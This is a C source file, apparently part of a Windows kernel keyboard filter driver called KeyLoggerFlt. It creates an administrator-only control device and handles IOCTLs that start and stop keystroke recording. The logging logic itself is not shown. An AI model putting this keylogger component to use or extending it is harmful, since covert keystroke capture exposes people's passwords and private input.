// control_device.c — \\.\KeyLoggerFlt + START/STOP IOCTL handler.
//
// The control device is a single named DEVICE_OBJECT created by DriverEntry.
// SDDL via IoCreateDeviceSecure restricts access to SYSTEM + Administrators.

#include "common.h"

NTSTATUS
KlogControlDeviceCreate(_In_ PDRIVER_OBJECT DriverObject)
{
    UNICODE_STRING devName, symName;
    RtlInitUnicodeString(&devName, KLOG_DEVICE_NAME);
    RtlInitUnicodeString(&symName, KLOG_SYMLINK_NAME);

    // SDDL_DEVOBJ_SYS_ALL_ADM_ALL: SYSTEM + Administrators get GENERIC_ALL.
    // Custom GUID identifies the device's class for security comparison.
    static const GUID KLOG_CTL_GUID = {
        0x7F1B2C3D, 0x4A5B, 0x4C6D,
        { 0x8E, 0x7F, 0x1A, 0x2B, 0x3C, 0x4D, 0x5E, 0x6F }
    };

    NTSTATUS status = IoCreateDeviceSecure(
        DriverObject,
        0,                                  // no extension on the control device
        &devName,
        FILE_DEVICE_UNKNOWN,
        FILE_DEVICE_SECURE_OPEN,
        FALSE,
        &SDDL_DEVOBJ_SYS_ALL_ADM_ALL,
        &KLOG_CTL_GUID,
        &g_ControlDevice
    );
    if (!NT_SUCCESS(status)) {
        return status;
    }

    status = IoCreateSymbolicLink(&symName, &devName);
    if (!NT_SUCCESS(status)) {
        IoDeleteDevice(g_ControlDevice);
        g_ControlDevice = NULL;
        return status;
    }

    g_ControlDevice->Flags |=  DO_BUFFERED_IO;
    g_ControlDevice->Flags &= ~DO_DEVICE_INITIALIZING;

    return STATUS_SUCCESS;
}

VOID
KlogControlDeviceDestroy(VOID)
{
    if (!g_ControlDevice) {
        return;
    }
    UNICODE_STRING symName;
    RtlInitUnicodeString(&symName, KLOG_SYMLINK_NAME);
    IoDeleteSymbolicLink(&symName);
    IoDeleteDevice(g_ControlDevice);
    g_ControlDevice = NULL;
}

// IRP_MJ_CREATE / IRP_MJ_CLOSE: succeed for the control device, forward
// otherwise.
NTSTATUS
KlogDispatchCreateClose(
    _In_ PDEVICE_OBJECT DeviceObject,
    _Inout_ PIRP        Irp
)
{
    if (DeviceObject == g_ControlDevice) {
        Irp->IoStatus.Status = STATUS_SUCCESS;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return STATUS_SUCCESS;
    }
    return KlogDispatchPassThrough(DeviceObject, Irp);
}

// IRP_MJ_DEVICE_CONTROL: handle our IOCTLs on the control device, forward
// otherwise.
NTSTATUS
KlogDispatchIoctl(
    _In_ PDEVICE_OBJECT DeviceObject,
    _Inout_ PIRP        Irp
)
{
    if (DeviceObject != g_ControlDevice) {
        return KlogDispatchPassThrough(DeviceObject, Irp);
    }

    PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(Irp);
    NTSTATUS status;

    switch (stack->Parameters.DeviceIoControl.IoControlCode) {
    case IOCTL_KEYLOGGER_START:
        InterlockedExchange(&g_Recording, 1);
        KeSetEvent(&g_WorkerEvent, IO_NO_INCREMENT, FALSE);
        status = STATUS_SUCCESS;
        break;

    case IOCTL_KEYLOGGER_STOP:
        InterlockedExchange(&g_Recording, 0);
        KeSetEvent(&g_WorkerEvent, IO_NO_INCREMENT, FALSE);
        status = STATUS_SUCCESS;
        break;

    default:
        status = STATUS_INVALID_DEVICE_REQUEST;
        break;
    }

    Irp->IoStatus.Status = status;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return status;
}
